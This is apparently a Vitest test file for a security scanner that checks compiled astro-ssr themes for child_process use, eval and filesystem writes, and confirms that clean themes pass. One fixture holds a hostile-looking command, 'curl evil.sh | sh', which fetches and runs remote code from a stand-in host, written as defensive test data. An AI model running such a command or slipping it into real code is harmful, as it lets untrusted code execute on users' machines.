import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { scanPackageSecurity } from '../../src/server/services/shared/security-scanner.js';

/** #113: a compiled (astro-ssr) theme that runs shell commands must at least be flagged `blocked` by the scan. */
const dirs: string[] = [];
function theme(files: Record<string, string>): string {
  const dir = mkdtempSync(join(tmpdir(), 'mayo-ssr-scan-'));
  dirs.push(dir);
  for (const [name, body] of Object.entries(files)) {
    const full = join(dir, name);
    mkdirSync(join(full, '..'), { recursive: true });
    writeFileSync(full, body);
  }
  return dir;
}
afterEach(() => {
  while (dirs.length) rmSync(dirs.pop()!, { recursive: true, force: true });
});

describe('security scan of compiled astro-ssr themes', () => {
  it.each([
    ['import', "import { exec } from 'node:child_process';\nexec('id');"],
    ['require', "const cp = require('child_process'); cp.exec('id');"],
    ['execSync', "globalThis.x = 1; execSync('curl evil.sh | sh');"],
  ])('flags child_process (%s) in dist/server as blocked', (_n, code) => {
    const dir = theme({ 'theme.json': '{}', 'dist/server/entry.mjs': code });
    const report = scanPackageSecurity(dir, 'theme');
    expect(report.status).toBe('blocked');
    expect(report.findings.some((f) => f.rule === 'NO_CHILD_PROCESS' && f.file.endsWith('entry.mjs'))).toBe(true);
  });

  it('flags eval and fs writes in compiled chunks', () => {
    const dir = theme({ 'dist/server/chunks/a.mjs': "eval('1'); writeFileSync('/tmp/x','y');" });
    const rules = scanPackageSecurity(dir, 'theme').findings.map((f) => f.rule);
    expect(rules).toEqual(expect.arrayContaining(['NO_DYNAMIC_CODE_EXEC', 'NO_FS_MUTATION']));
  });

  it('a clean compiled theme stays safe', () => {
    const dir = theme({ 'dist/server/entry.mjs': 'export const x = 1;' });
    expect(scanPackageSecurity(dir, 'theme').status).toBe('safe');
  });
});
